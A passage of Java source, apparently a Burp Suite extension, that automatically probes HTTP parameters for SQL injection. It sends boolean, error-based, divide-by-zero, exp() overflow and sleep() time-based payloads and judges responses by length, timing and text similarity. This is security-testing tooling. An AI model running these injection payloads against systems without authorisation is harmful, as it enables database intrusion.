                                        fuzzyVuln = diffPoc2Poc3 >= 10 && diffPoc3Poc4 <= 5;
                                    }
                                    appendLog(String.format("  模糊查询测试 [%s] len(poc2=%d, poc3=%d, poc4=%d) diff(p2,p3)=%d diff(p3,p4)=%d result=%s",
                                            key, poc2Len, poc3Len, poc4Len, diffPoc2Poc3, diffPoc3Poc4, fuzzyVuln));
                                }
                            }
                        }
                    }
                    if (fuzzyVuln) {
                        stopAfterCurrentRule = true;
                    }

                    // 报错注入检测（对四个 payload 的响应逐一检测）
                    errorVuln = false;
                    errorSign = "";
                    if (!stopAfterCurrentRule && !compiledErrorPatterns.isEmpty()) {
                        outer:
                        for (int qi = 0; qi < 4; qi++) {
                            if (quoteResults[qi] == null) continue;
                            HttpResponse qResp = quoteResults[qi].response();
                            if (qResp == null) continue;
                            String respBody = qResp.bodyToString();
                            String matchedPattern = findMatchedErrorPattern(respBody);
                            if (matchedPattern != null) {
                                String shortPat = matchedPattern.length() > 20 ? matchedPattern.substring(0, 20) + "..." : matchedPattern;
                                errorSign = "✔ 报错:" + shortPat;
                                errorVuln = true;
                                appendLog("【报错注入】参数:" + key
                                        + " payload:" + value + quotePayloads[qi]
                                        + " 匹配:" + matchedPattern);
                                break outer;
                            }
                        }
                    }
                    if (errorVuln) {
                        stopAfterCurrentRule = true;
                    }

                    // 规则命中后停止后续检测，但保留 div 检测
                    {
                        String[] divPayloads = {"'||1/0||'", "'||1/1||'"};
                        int[] divLens = new int[2];
                        for (int di = 0; di < 2; di++) {
                            String payloadValue = value + divPayloads[di];
                            HttpRequest divReq = buildMutatedRequest(req, target, payloadValue);
                            long t1 = System.currentTimeMillis();
                            HttpRequestResponse divResult = sendRequestWithInterval(divReq);
                            long cost = System.currentTimeMillis() - t1;
                            sentRequests++;
                            if (cost > SINGLE_REQUEST_SLOW_MS) slowDetected = true;
                            HttpResponse divResp = divResult.response();
                            boolean divOk = (divResp != null && divResp.statusCode() >= 200 && divResp.statusCode() < 300);
                            if (divOk && cost < quickBaselineCost) quickBaselineCost = cost;
                            divLens[di] = divOk ? divResp.body().length() : 0;
                            int code = divOk ? divResp.statusCode() : 0;
                            HttpRequestResponse divDisplay = buildDisplayMessage(divReq, divResult);
                            LogEntry detail = addDetailEntry(new LogEntry(count.get(), toolFlag, divDisplay,
                                    divReq.url().toString(),
                                    key, payloadValue, "", requestMd5, (int) cost, "end", code, false));
                            paramEntries.add(detail);
                            divEntries.add(detail);
                        }
                        boolean dCond1 = Math.abs(divLens[1] - baseRespLen) <= 10;
                        boolean dCond2 = Math.abs(divLens[1] - divLens[0]) >= 10;
                        divVuln = dCond1 && dCond2;
                        appendLog(String.format("  除零测试 [%s] len(base=%d, 1/0=%d, 1/1=%d)",
                                key, baseRespLen, divLens[0], divLens[1]));
                        if (divVuln) {
                            stopAfterCurrentRule = true;
                        }
                    }

                    if (!stopAfterCurrentRule && !slowDetected) {
                        // Oracle exp 检测：'||exp(200)||' / '||exp(11111)||' / '||exp(2222)||'
                        String[] expPayloads = {"'||exp(200)||'", "'||exp(11111)||'", "'||exp(2222)||'"};
                        int[] expLens = new int[3];
                        HttpResponse[] expResponses = new HttpResponse[3];
                        boolean[] expOkFlags = new boolean[3];
                        for (int ei = 0; ei < 3; ei++) {
                            String payloadValue = value + expPayloads[ei];
                            HttpRequest expReq = buildMutatedRequest(req, target, payloadValue);
                            long t1 = System.currentTimeMillis();
                            HttpRequestResponse expResult = sendRequestWithInterval(expReq);
                            long cost = System.currentTimeMillis() - t1;
                            sentRequests++;
                            if (cost > SINGLE_REQUEST_SLOW_MS) slowDetected = true;
                            HttpResponse expResp = expResult.response();
                            boolean expOk = (expResp != null && expResp.statusCode() >= 200 && expResp.statusCode() < 300);
                            expResponses[ei] = expResp;
                            expOkFlags[ei] = expOk;
                            if (expOk && cost < quickBaselineCost) quickBaselineCost = cost;
                            expLens[ei] = expOk ? expResp.body().length() : 0;
                            int code = expOk ? expResp.statusCode() : 0;
                            HttpRequestResponse expDisplay = buildDisplayMessage(expReq, expResult);
                            LogEntry detail = addDetailEntry(new LogEntry(count.get(), toolFlag, expDisplay,
                                    expReq.url().toString(),
                                    key, payloadValue, "", requestMd5, (int) cost, "end", code, false));
                            paramEntries.add(detail);
                            expEntries.add(detail);
                        }
                        boolean eCond1 = Math.abs(expLens[0] - baseRespLen) <= 15;
                        boolean eCond2 = Math.abs(expLens[1] - expLens[0]) >= 15;
                        double simExp2222Exp11111 = 0.0;
                        boolean eCond3 = false;
                        if (expOkFlags[1] && expOkFlags[2]) {
                            simExp2222Exp11111 = textSimilarity(expResponses[2].bodyToString(), expResponses[1].bodyToString());
                            eCond3 = simExp2222Exp11111 > 0.90;
                        }
                        expVuln = eCond1 && eCond2 && eCond3;
                        appendLog(String.format("  exp测试 [%s] len(base=%d, exp200=%d, exp11111=%d, exp2222=%d) sim(exp2222,exp11111)=%.4f",
                                key, baseRespLen, expLens[0], expLens[1], expLens[2], simExp2222Exp11111));
                        if (expVuln) {
                            stopAfterCurrentRule = true;
                        }

                        // 括号模糊查询延时注入：
                        // 1. value' 与 value'' 响应体长度差 <= 5
                        // 2. value')+and+sleep(5)--+ 与原始请求时间差 >= 5000ms
                        // 3. value')+and+sleep(5)--+ 比 value')+and+sleep(2)--+ 慢 >= 2000ms
                        if (!stopAfterCurrentRule) {
                            boolean quoteLenClose = Math.abs(len1 - len2) <= 5;
                            String sleep5Payload = "')+and+sleep(5)--+";
                            String sleep5Value = value + sleep5Payload;
                            HttpRequest sleepReq = buildMutatedRequest(req, target, sleep5Value);
                            long t1 = System.currentTimeMillis();
                            HttpRequestResponse sleepResult = sendRequestWithInterval(sleepReq);
                            long sleep5Cost = System.currentTimeMillis() - t1;
                            sentRequests++;
                            if (sleep5Cost > SINGLE_REQUEST_SLOW_MS) slowDetected = true;
                            HttpResponse sleepResp = sleepResult.response();
                            boolean sleepOk = (sleepResp != null && sleepResp.statusCode() >= 200 && sleepResp.statusCode() < 300);
                            int code = sleepOk ? sleepResp.statusCode() : 0;
                            HttpRequestResponse sleepDisplay = buildDisplayMessage(sleepReq, sleepResult);
                            LogEntry detail = addDetailEntry(new LogEntry(count.get(), toolFlag, sleepDisplay,
                                    sleepReq.url().toString(),
                                    key, sleep5Value, "", requestMd5, (int) sleep5Cost, "end", code, false));
                            paramEntries.add(detail);
                            sleepEntries.add(detail);

                            String sleep2Payload = "')+and+sleep(2)--+";
                            String sleep2Value = value + sleep2Payload;
                            HttpRequest sleep2Req = buildMutatedRequest(req, target, sleep2Value);
                            long t2 = System.currentTimeMillis();
                            HttpRequestResponse sleep2Result = sendRequestWithInterval(sleep2Req);
                            long sleep2Cost = System.currentTimeMillis() - t2;
                            sentRequests++;
                            if (sleep2Cost > SINGLE_REQUEST_SLOW_MS) slowDetected = true;
                            HttpResponse sleep2Resp = sleep2Result.response();
                            boolean sleep2Ok = (sleep2Resp != null && sleep2Resp.statusCode() >= 200 && sleep2Resp.statusCode() < 300);
                            int sleep2Code = sleep2Ok ? sleep2Resp.statusCode() : 0;
                            HttpRequestResponse sleep2Display = buildDisplayMessage(sleep2Req, sleep2Result);
                            LogEntry sleep2Detail = addDetailEntry(new LogEntry(count.get(), toolFlag, sleep2Display,
                                    sleep2Req.url().toString(),
                                    key, sleep2Value, "", requestMd5, (int) sleep2Cost, "end", sleep2Code, false));
                            paramEntries.add(sleep2Detail);
                            sleepEntries.add(sleep2Detail);

                            long baseCostMs = (quickBaselineCost == Long.MAX_VALUE) ? 0 : quickBaselineCost;
                            long diffBaseMs = sleep5Cost - baseCostMs;
                            long diffSleepMs = sleep5Cost - sleep2Cost;
                            sleepVuln = quoteLenClose && diffBaseMs >= 5000 && diffSleepMs >= 2000;
                            appendLog(String.format("  括号延时测试 [%s] len(value'=%d, value''=%d, diff=%d) cost(base=%dms, sleep5=%dms, sleep2=%dms, diffBase=%dms, diffSleep=%dms) result=%s",
                                    key, len1, len2, Math.abs(len1 - len2), baseCostMs, sleep5Cost, sleep2Cost, diffBaseMs, diffSleepMs, sleepVuln));
                        }
                    } else {
                        appendLog(scanId + " 参数=" + key + " 已命中规则或请求偏慢，跳过 exp/sleep 检测");
                    }

                }

                // 自定义 payload 检测（附加 payload，独立发送）
                boolean diyVuln = false;
                String  diySign = "";
                if (!stopAfterCurrentRule && jTextAreaInt == 1) {
                    for (String payload : jTextAreaData1.split("\n")) {
                        if (slowDetected) {
                            appendLog(scanId + " 参数=" + key + " 请求偏慢，跳过剩余diy payload");
                            break;
                        }
                        payload = payload.trim();
                        if (payload.isEmpty()) continue;

                        String useValue = (diyPayload2 == 1) ? "" : value;
                        HttpRequest diyReq;
                        long t1 = System.currentTimeMillis();
                        diyReq = buildMutatedRequest(req, target, useValue + payload);
                        HttpRequestResponse diyResult = sendRequestWithInterval(diyReq);
                        long cost = System.currentTimeMillis() - t1;
                        sentRequests++;
                        if (cost > SINGLE_REQUEST_SLOW_MS) slowDetected = true;

                        HttpResponse diyResp = diyResult.response();
                        boolean diyOk = (diyResp != null && diyResp.statusCode() >= 200 && diyResp.statusCode() < 300);
                        int code = diyOk ? diyResp.statusCode() : 0;
                        String diyChangeSign = "";

                        if (cost >= 3000) {
                            diyChangeSign = "time > 3s";
                            if (disableBuiltinPayloads != 1) {
                                diyVuln = true;
                                diySign = diyChangeSign;
                                appendLog("【时间注入】参数:" + key + " payload:" + useValue + payload);
                            } else {
                                appendLog("【时间偏慢-不计为注入】参数:" + key + " payload:" + useValue + payload + " cost=" + cost + "ms");
                            }
                        }

                        // 报错检测也对自定义 payload 生效
                        if (!diyVuln && !compiledErrorPatterns.isEmpty() && diyOk) {
                            String respBody = diyResp.bodyToString();
                            String matchedPattern = findMatchedErrorPattern(respBody);
                            if (matchedPattern != null) {
                                String shortPat = matchedPattern.length() > 20 ? matchedPattern.substring(0, 20) + "..." : matchedPattern;
                                diyChangeSign = "✔ 报错:" + shortPat;
                                diyVuln = true;
                                diySign = diyChangeSign;
                                appendLog("【报错注入-diy】参数:" + key
                                        + " payload:" + useValue + payload
                                        + " 匹配:" + matchedPattern);
                            }
                        }

                        HttpRequestResponse diyDisplay = buildDisplayMessage(diyReq, diyResult);
                        LogEntry detail = addDetailEntry(new LogEntry(count.get(), toolFlag, diyDisplay,
                                diyReq.url().toString(),
                                key, useValue + payload, diyChangeSign, requestMd5, (int) cost, "end", code, false));
                        paramEntries.add(detail);
                        diyEntries.add(detail);
                    }
                    if (diyVuln) {
                        stopAfterCurrentRule = true;
                    }
                }

                // ── 汇总当前参数结论 ────────────────────────────
                boolean paramVuln = quoteVuln || numVuln || commaVuln || dmOrderbyVuln || db2OrderbyVuln || parenCloseVuln || fuzzyVuln || backtickVuln || expVuln || divVuln || sleepVuln || errorVuln || diyVuln;
                List<String> triggeredSigns = new ArrayList<>();
                if (quoteVuln) {
                    triggeredSigns.add("✔ 单引号拼接注入");
                    appendLog(String.format("【单引号拼接注入】参数:%s  条件: ①|%d-%d|<=5 ②|%d-%d|<=5 ③|%d-%d|>5",
                            key, len2, len4, len1, len3, len1, len2));
                }
                if (numVuln) {
                    triggeredSigns.add("✔ 数字型注入");
                    appendLog("【数字型注入】参数:" + key + " 触发 value-0-0-0/value-abc 相似度规则");
                }
                if (commaVuln) {
                triggeredSigns.add("✔ limit注入");
                appendLog("【limit注入】参数:" + key + " 触发逗号表达式 Jaccard 规则");
                }
                if (dmOrderbyVuln) {
                    triggeredSigns.add("✔ dm_orderby注入");
                    appendLog("【dm_orderby注入】参数:" + key + " 触发达梦 ORDER BY CASE 1/0 Jaccard 规则");
                }
                if (db2OrderbyVuln) {
                    triggeredSigns.add("✔ db2_orderby注入");
                    appendLog("【db2_orderby注入】参数:" + key + " 触发 DB2 ORDER BY CASE json(a) Jaccard 规则");
                }
                if (parenCloseVuln) {
                    triggeredSigns.add("✔ 括号闭合注入");
                    appendLog("【括号闭合注入】参数:" + key + " 触发 value') and 1=1/1=2 布尔 Jaccard 规则");
                }
                if (fuzzyVuln) {
                    triggeredSigns.add("✔ 模糊查询注入");
                    appendLog("【模糊查询注入】参数:" + key + " 触发 value' -> or 1=1 -> or 1=2 规则");
                }
                if (backtickVuln) {
                    triggeredSigns.add("✔ 反引号注入");
                    appendLog("【反引号注入】参数:" + key + " 触发 value` -> sleep(2) -> sleep(5) 时间规则");
                }
                if (expVuln) {
                    triggeredSigns.add("✔ 表达式注入(exp)");
                    appendLog("【表达式注入】参数:" + key + " 触发 exp(200)/exp(11111) 规则");
                }
                if (divVuln) {
                    triggeredSigns.add("✔ 表达式注入(除零)");
                    appendLog("【表达式注入】参数:" + key + " 触发 1/0 与 1/1 规则");
                }
                if (sleepVuln) {
                    triggeredSigns.add("✔ 括号模糊查询延时注入");
                    appendLog("【括号模糊查询延时注入】参数:" + key + " 触发 value' / value'' + sleep(5) 规则");
                }
                if (errorVuln) triggeredSigns.add(errorSign);
                if (diyVuln)   triggeredSigns.add(diySign);

                String paramSign = String.join(" | ", triggeredSigns);

                if (paramVuln) {
                    changeSign1 = " ✔";
                    anyVulnFound = true;
                    appendLog("【疑似注入】URL:" + req.url() + " 参数:" + key + " 结论:" + paramSign);
                }

                if (paramVuln) {
                    if (quoteVuln) markEntries(quoteEntries, "✔ 单引号拼接注入");
                    if (numVuln) markEntries(numEntries, "✔ 数字型注入");
                    if (commaVuln) markEntries(commaEntries, "✔ limit注入");
                    if (dmOrderbyVuln) markEntries(commaEntries, "✔ dm_orderby注入");
                    if (db2OrderbyVuln) markEntries(commaEntries, "✔ db2_orderby注入");
                    if (parenCloseVuln) markEntries(parenCloseEntries, "✔ 括号闭合注入");
                    if (fuzzyVuln) markEntries(fuzzyEntries, "✔ 模糊查询注入");
                    if (backtickVuln) markEntries(backtickEntries, "✔ 反引号注入");
                    if (expVuln) markEntries(expEntries, "✔ 表达式注入(exp)");
                    if (divVuln) markEntries(divEntries, "✔ 表达式注入(除零)");
                    if (sleepVuln) markEntries(sleepEntries, "✔ 括号模糊查询延时注入");
                    if (errorVuln) markEntries(quoteEntries, errorSign);
                    if (diyVuln) markEntries(diyEntries, diySign);

                    for (LogEntry entry : paramEntries) {
                        entry.isVulnRow = true;
                    }
                }
            }

            // 更新主表该行状态
            final String sign = changeSign1;
            final boolean vuln = anyVulnFound;
            synchronized (log) {
                for (LogEntry entry : log) {
                    if (requestMd5.equals(entry.dataMd5)) {
                        entry.state     = "end!" + sign;
                        entry.isVulnRow = vuln;
                    }
                }
            }
            if (requestMd5.equals(dataMd5Id)) {
                requestDetailRefresh();
            }
            appendLog(scanId + " 检测完成 URL=" + req.url() + " 结果=" + (vuln ? "疑似注入" : "未命中"));
            SwingUtilities.invokeLater(this::fireTableDataChanged);
        } catch (ScanAbortedException aborted) {
            appendLog(scanId + " 扫描已取消 URL=" + req.url());
        } finally {
            currentScanGeneration.remove();
        }
    }

    // =========================================================
    // 日志追加
    // =========================================================
    private void cancelAllScans() {
        long gen = scanGeneration.incrementAndGet();
        appendLog("已取消所有未完成的扫描任务（generation=" + gen + "）");
    }

    private void appendLog(String msg) {
        stdout.println(msg);
        if (logTextArea != null) {
            SwingUtilities.invokeLater(() -> {
                logTextArea.append(msg + "\n");
                logTextArea.setCaretPosition(logTextArea.getDocument().getLength());
            });
        }
    }

    private void refreshCompiledErrorPatterns() {
        List<Pattern> compiled = new ArrayList<>();
        for (String pat : diyErrorText.split("\n")) {
            String v = pat.trim();
            if (v.isEmpty()) continue;
            try {
                compiled.add(Pattern.compile(v, Pattern.DOTALL | Pattern.CASE_INSENSITIVE));
            } catch (Exception ignored) {}
        }
        compiledErrorPatterns = compiled;
    }

    private String findMatchedErrorPattern(String respBody) {
        for (Pattern p : compiledErrorPatterns) {
            if (p.matcher(respBody).find()) {
                return p.pattern();
            }
        }
        return null;
    }

    private double textSimilarity(String a, String b) {
        if (a == null || b == null) return 0.0;
        if (a.equals(b)) return 1.0;
        int maxLen = Math.max(a.length(), b.length());
        if (maxLen == 0) return 1.0;
        int dist = levenshteinDistance(a, b);
        return 1.0 - ((double) dist / maxLen);
    }

    private int levenshteinDistance(String a, String b) {
        int n = a.length();
        int m = b.length();
        if (n == 0) return m;
        if (m == 0) return n;

        int[] prev = new int[m + 1];
        int[] curr = new int[m + 1];

        for (int j = 0; j <= m; j++) {
            prev[j] = j;
        }

        for (int i = 1; i <= n; i++) {
            curr[0] = i;
            char ca = a.charAt(i - 1);
            for (int j = 1; j <= m; j++) {
                int cost = (ca == b.charAt(j - 1)) ? 0 : 1;
                int del = prev[j] + 1;
                int ins = curr[j - 1] + 1;
                int sub = prev[j - 1] + cost;
                curr[j] = Math.min(Math.min(del, ins), sub);
            }
            int[] tmp = prev;
            prev = curr;
            curr = tmp;
        }

        return prev[m];
    }

    private double jaccardSimilarity(String a, String b) {
        if (a == null || b == null) return 0.0;
        Set<String> setA = tokenizeForJaccard(a);
        Set<String> setB = tokenizeForJaccard(b);
        if (setA.isEmpty() && setB.isEmpty()) return 1.0;

        Set<String> intersection = new HashSet<>(setA);
        intersection.retainAll(setB);

        Set<String> union = new HashSet<>(setA);
        union.addAll(setB);

        if (union.isEmpty()) return 1.0;
        return (double) intersection.size() / union.size();
    }

    private Set<String> tokenizeForJaccard(String text) {
        Set<String> tokens = new HashSet<>();
        String normalized = text.toLowerCase();
        String[] parts = normalized.split("[^a-z0-9\\u4e00-\\u9fa5]+");
        for (String part : parts) {
            if (!part.isEmpty()) {
                tokens.add(part);
            }
        }
        return tokens;
    }

    private HttpRequestResponse sendRequestWithInterval(HttpRequest req) {
        Long gen = currentScanGeneration.get();
        if (gen != null && scanGeneration.get() != gen) {
            throw new ScanAbortedException();
        }
        Semaphore semaphore = requestSemaphore;
        boolean acquired = false;
        try {
            semaphore.acquire();
            acquired = true;
            if (gen != null && scanGeneration.get() != gen) {
                throw new ScanAbortedException();
            }
            // Rebuilt requests are HTTP/1.1 and must be sent as HTTP/1.1, otherwise
            // Burp upgrades them and applies HTTP/2 chunked framing to the body.
            // Untouched HTTP/2 requests keep the default mode.
            if ("HTTP/1.1".equalsIgnoreCase(req.httpVersion())) {
                return http.sendRequest(req, HttpMode.HTTP_1);
            }
            return http.sendRequest(req);
        } catch (InterruptedException ie) {
            Thread.currentThread().interrupt();
            throw new RuntimeException("Request interrupted while waiting for concurrency permit", ie);
        } finally {
            if (acquired) {
                semaphore.release();
            }
        }
    }

    private HttpRequestResponse buildDisplayMessage(HttpRequest sentRequest, HttpRequestResponse actualResult) {
        HttpRequest displayRequest = sentRequest;
        if (actualResult != null && actualResult.request() != null) {
            displayRequest = actualResult.request();
        }
        return HttpRequestResponse.httpRequestResponse(displayRequest, actualResult.response());
    }

    private String extractHost(String url) {
        try {
            URI uri = URI.create(url);
            String h = uri.getHost();
            if (h != null && !h.trim().isEmpty()) return h.toLowerCase();
        } catch (Exception ignored) {}
        try {
            String u = url;
            int schemeIdx = u.indexOf("://");
            if (schemeIdx >= 0) u = u.substring(schemeIdx + 3);
            int slash = u.indexOf('/');
            if (slash >= 0) u = u.substring(0, slash);
            int colon = u.indexOf(':');
            if (colon >= 0) u = u.substring(0, colon);
            return u.toLowerCase();
        } catch (Exception ignored) {
            return "";
        }
    }

    private boolean isWhitelistedHost(String host, String rules) {
        String h = host == null ? "" : host.trim().toLowerCase();
        if (h.isEmpty()) return false;
        if (rules == null || rules.trim().isEmpty()) return true;

        for (String raw : rules.split(",")) {
            String rule = raw.trim().toLowerCase();
            if (rule.isEmpty()) continue;
            if (matchesWhiteRule(h, rule)) return true;
        }
        return false;
    }

    private boolean matchesWhiteRule(String host, String rule) {
        if ("*".equals(rule) || "all".equals(rule)) return true;
        if (rule.startsWith("*.")) {
            String root = rule.substring(2);
            return host.equals(root) || host.endsWith("." + root);
        }
        return host.equals(rule);
    }

    private LogEntry addDetailEntry(LogEntry entry) {
        synchronized (log2) {
            log2.add(entry);
        }

        String selectedMd5 = dataMd5Id;
        if (selectedMd5 != null && selectedMd5.equals(entry.dataMd5)) {
            synchronized (log3) {
                log3.add(entry);
            }
            requestDetailRefresh();
        }
        return entry;
    }

    private void requestDetailRefresh() {
        if (detailRefreshPending.incrementAndGet() > 1) {
            return;
        }
        SwingUtilities.invokeLater(() -> {
            detailRefreshPending.set(0);
            model.fireTableDataChanged();
        });
    }

    private void markEntries(List<LogEntry> entries, String sign) {
        for (LogEntry entry : entries) {
            if (entry.change == null || entry.change.trim().isEmpty()) {
                entry.change = sign;
            } else if (!entry.change.contains(sign)) {
                entry.change = entry.change + " | " + sign;
            }
            entry.isVulnRow = true;
        }
    }

    private HttpRequest buildMutatedRequest(HttpRequest req, ScanTarget target, String newValue) {
        if (target.isHeaderTarget) {
            return toCleanHttp11IfHttp2(req, updateHeaderValue(req, target.name, newValue));
        }
        if (target.isPathTarget) {
            return toCleanHttp11IfHttp2(req, updatePathValue(req, target.pathIndex, newValue));
        }
        if (target.isJsonPathTarget) {
            HttpRequest jsonReq = buildJsonPathRequest(req, target.jsonValueStart, target.jsonValueEnd, newValue);
            if (jsonReq != req) return jsonReq;
            return req;
        }
        if (target.isEncodedXmlTarget) {
            HttpRequest xmlReq = buildEncodedXmlRequest(req, target, newValue);
            if (xmlReq != req) return xmlReq;
            return req;
        }
        if (target.isEncodedJsonTarget) {
            HttpRequest jsonUrlReq = buildEncodedJsonUrlRequest(req, target, newValue);
            if (jsonUrlReq != req) return jsonUrlReq;
            return req;
        }
        HttpParameterType type = target.paramType;
        if (type == HttpParameterType.URL) {
            HttpRequest urlReq = buildUrlParamRequest(req, target.name, newValue);
            if (urlReq != req) return urlReq;
        }
        boolean xmlLike = isXmlBody(req);

        if (xmlLike && isChunkedTransfer(req)) {
            return req;
        }

        if (xmlLike) {
            HttpRequest xmlReq = buildXmlRequest(req, target.name, newValue);
            if (xmlReq != req) return xmlReq;
            return req;
        }

        if (type == HttpParameterType.BODY) {
            HttpRequest formReq = buildFormBodyParamRequest(req, target.name, newValue);
            if (formReq != req) return formReq;
        }

        HttpRequest updated = req.withUpdatedParameters(HttpParameter.parameter(target.name, newValue, type));
        return toCleanHttp11IfHttp2(req, updated);
    }

    /**
     * Any Montoya mutation on a captured HTTP/2 request can make Burp serialize
     * chunked framing into the HTTP/2 message, which the server rejects with 400.
     * Rebuild such mutated requests as clean HTTP/1.1 before sending.
     */
    private HttpRequest toCleanHttp11IfHttp2(HttpRequest original, HttpRequest mutated) {
        if (mutated == null || mutated == original) return mutated;
        if ("HTTP/1.1".equalsIgnoreCase(mutated.httpVersion())) return mutated;
        if (!"HTTP/2".equalsIgnoreCase(original.httpVersion())) return mutated;
        return buildRawHttp11Request(mutated, mutated.path(), mutated.bodyToString());
    }

    /**
     * Replaces one parameter in an application/x-www-form-urlencoded (or plain name=value)
     * body and lets normalizeBodyFraming recalculate Content-Length. This avoids sending
     * a body whose framing headers disagree with the updated parameter value.
     */
    private HttpRequest buildFormBodyParamRequest(HttpRequest req, String paramName, String newValue) {
        String body = req.bodyToString();
        if (body == null || body.isEmpty()) return req;
        if (findRawFormValue(body, paramName) == null) return req;
        String encoded = urlEncodeQueryValue(newValue);
        String updated = replaceRawFormValue(body, paramName, encoded);
        if (updated.equals(body)) return req;
        return withUpdatedBodySafely(req, updated);
    }

    /**
     * Burp's normalized representation of captured HTTP/2 requests gets rewritten
     * with Transfer-Encoding: chunked (plus random chunk extensions) when its body
     * is changed through withBody or http2Request. Those requests are rejected by
     * the HTTP/2 server, giving zero-length responses. Rebuild modified-body
     * requests as a plain HTTP/1.1 request instead; the target negotiates TLS and
     * parses the same method, headers and body.
     */
    private HttpRequest withUpdatedBodySafely(HttpRequest req, String newBody) {
        if ("HTTP/1.1".equalsIgnoreCase(req.httpVersion())) {
            return req.withBody(newBody);
        }
        return buildRawHttp11BodyRequest(req, newBody);
    }

    private HttpRequest buildRawHttp11BodyRequest(HttpRequest req, String newBody) {
        return buildRawHttp11Request(req, req.path(), newBody);
    }

    private HttpRequest buildRawHttp11Request(HttpRequest req, String requestPath, String newBody) {
        try {
            String host = req.headerValue("Host");
            if (host == null || host.trim().isEmpty()) {
                host = req.httpService().host();
                int port = req.httpService().port();
                boolean defaultPort = req.httpService().secure() ? port == 443 : port == 80;
                if (!defaultPort) host = host + ":" + port;
            }
            StringBuilder raw = new StringBuilder();
            raw.append(req.method()).append(' ').append(requestPath).append(" HTTP/1.1\r\n");
            for (HttpHeader h : req.headers()) {
                String n = h.name();
                if (n == null) continue;
                String lower = n.toLowerCase();
                if (lower.startsWith(":") || lower.equals("host") || lower.equals("content-length")
                        || lower.equals("transfer-encoding")) {
                    continue;
                }
                raw.append(n).append(": ").append(h.value()).append("\r\n");
            }
            raw.append("Host: ").append(host).append("\r\n");
            int bodyLength = newBody == null ? 0 : newBody.getBytes(StandardCharsets.UTF_8).length;
            if (bodyLength > 0) {
                raw.append("Content-Length: ").append(bodyLength).append("\r\n");
            }
            raw.append("\r\n");
            if (newBody != null) raw.append(newBody);
            return HttpRequest.httpRequest(req.httpService(), raw.toString());
        } catch (Throwable ignored) {
            return req.withBody(newBody);
        }
    }

    private HttpRequest buildUrlParamRequest(HttpRequest req, String paramName, String newValue) {
        try {
            String[] urlParts = splitUrlQuery(req.url().toString());
            if (urlParts == null) return req;
            String encodedValue = urlEncodeQueryValue(newValue);
            String updatedQuery = replaceRawFormValue(urlParts[1], paramName, encodedValue);
            if (updatedQuery.equals(urlParts[1])) return req;

            String path = req.path();
            int q = path.indexOf('?');
            String basePath = q >= 0 ? path.substring(0, q) : path;
            HttpRequest fresh = buildRawHttp11Request(req, basePath + "?" + updatedQuery, req.bodyToString());
            if (fresh != null && fresh != req) return fresh;

            return req.withUpdatedParameters(HttpParameter.parameter(paramName, newValue, HttpParameterType.URL));
        } catch (Exception ignored) {
            return req;
        }
    }

    private HttpRequest buildEncodedJsonUrlRequest(HttpRequest req, ScanTarget target, String newValue) {
        try {
            String[] urlParts = splitUrlQuery(req.url().toString());
            if (urlParts == null) return req;
            String rawValue = findRawFormValue(urlParts[1], target.wrapperParam);
            if (rawValue == null) return req;

            String decoded = rawValue;
            for (int i = 0; i < target.wrapperEncodeDepth; i++) {
                String next = urlDecode(decoded);
                if (next.equals(decoded)) return req;
                decoded = next;
            }
            if (target.jsonValueStart < 0 || target.jsonValueEnd < target.jsonValueStart
                    || target.jsonValueEnd > decoded.length()) {
                return req;
            }

            String literal = "\"" + escapeJson(newValue) + "\"";
            String mutated = decoded.substring(0, target.jsonValueStart) + literal + decoded.substring(target.jsonValueEnd);

            // Montoya HttpRequest has no public URL setter. withUpdatedParameters is the
            // working API for query values; hand it the value in the encoding layer
            // immediately below the raw query layer so it performs the final encode.
            String apiValue = mutated;
            int extraLayers = Math.max(0, target.wrapperEncodeDepth - 1);
            for (int i = 0; i < extraLayers; i++) {
                apiValue = urlEncodeQueryValue(apiValue);
            }
            HttpRequest viaApi = req.withUpdatedParameters(
                    HttpParameter.parameter(target.wrapperParam, apiValue, HttpParameterType.URL));
            if (isUrlChanged(req, viaApi)) return viaApi;

            String encoded = mutated;
            int encodePasses = Math.max(1, target.wrapperEncodeDepth);
            for (int i = 0; i < encodePasses; i++) {
                encoded = urlEncodeQueryValue(encoded);
            }
            String updatedQuery = replaceRawFormValue(urlParts[1], target.wrapperParam, encoded);
            if (updatedQuery.equals(urlParts[1])) return req;
            String newUrl = urlParts[0] + "?" + updatedQuery + urlParts[2];
            return applyRequestUrl(req, newUrl);
        } catch (Exception ignored) {
            return req;
        }
    }

    private HttpRequest updateHeaderValue(HttpRequest req, String headerName, String newValue) {
        HttpRequest updated = tryInvokeRequestMethod(req, "withUpdatedHeader", headerName, newValue);
        if (updated != req) return updated;
        return tryInvokeRequestMethod(req, "withAddedHeader", headerName, newValue);
    }

    private HttpRequest updatePathValue(HttpRequest req, int pathIndex, String newValue) {
        try {
            URI uri = URI.create(req.url().toString());
            String rawPath = uri.getRawPath();
            if (rawPath == null || rawPath.isEmpty()) return req;

            String[] parts = rawPath.split("/", -1);
            int current = -1;
            for (int i = 0; i < parts.length; i++) {
                if (parts[i] == null || parts[i].isEmpty()) continue;
                current++;
                if (current == pathIndex) {
                    parts[i] = urlEncodePathSegment(newValue);
                    break;
                }
            }

            StringBuilder pathBuilder = new StringBuilder();
            for (int i = 0; i < parts.length; i++) {
                if (i > 0) pathBuilder.append('/');
                pathBuilder.append(parts[i]);
            }

            StringBuilder newUrl = new StringBuilder();
            newUrl.append(uri.getScheme()).append("://").append(uri.getRawAuthority());
            newUrl.append(pathBuilder);
            if (uri.getRawQuery() != null && !uri.getRawQuery().isEmpty()) {
                newUrl.append('?').append(uri.getRawQuery());
            }
            if (uri.getRawFragment() != null && !uri.getRawFragment().isEmpty()) {
                newUrl.append('#').append(uri.getRawFragment());
            }

            if ("HTTP/2".equalsIgnoreCase(req.httpVersion())) {
                String pathWithQuery = pathBuilder.toString();
                if (uri.getRawQuery() != null && !uri.getRawQuery().isEmpty()) {
                    pathWithQuery += "?" + uri.getRawQuery();
                }
                return buildRawHttp11Request(req, pathWithQuery, req.bodyToString());
            }

            HttpRequest updated = applyRequestPath(req, newUrl.toString());
            if (updated == req) {
                appendLog("Path改写失败，跳过该payload: " + newUrl);
                return req;
            }
            return updated;
        } catch (Exception ignored) {
            return req;
        }
    }

    private HttpRequest applyRequestUrl(HttpRequest req, String newUrl) {
        HttpRequest updated = tryInvokeRequestMethod(req, "withUrl", newUrl);
        if (isUrlChanged(req, updated)) return updated;

        updated = tryInvokeRequestMethod(req, "withUpdatedUrl", newUrl);
        if (isUrlChanged(req, updated)) return updated;

        try {
            URI targetUri = new URI(newUrl);
            updated = tryInvokeRequestMethod(req, "withUrl", targetUri);
            if (isUrlChanged(req, updated)) return updated;

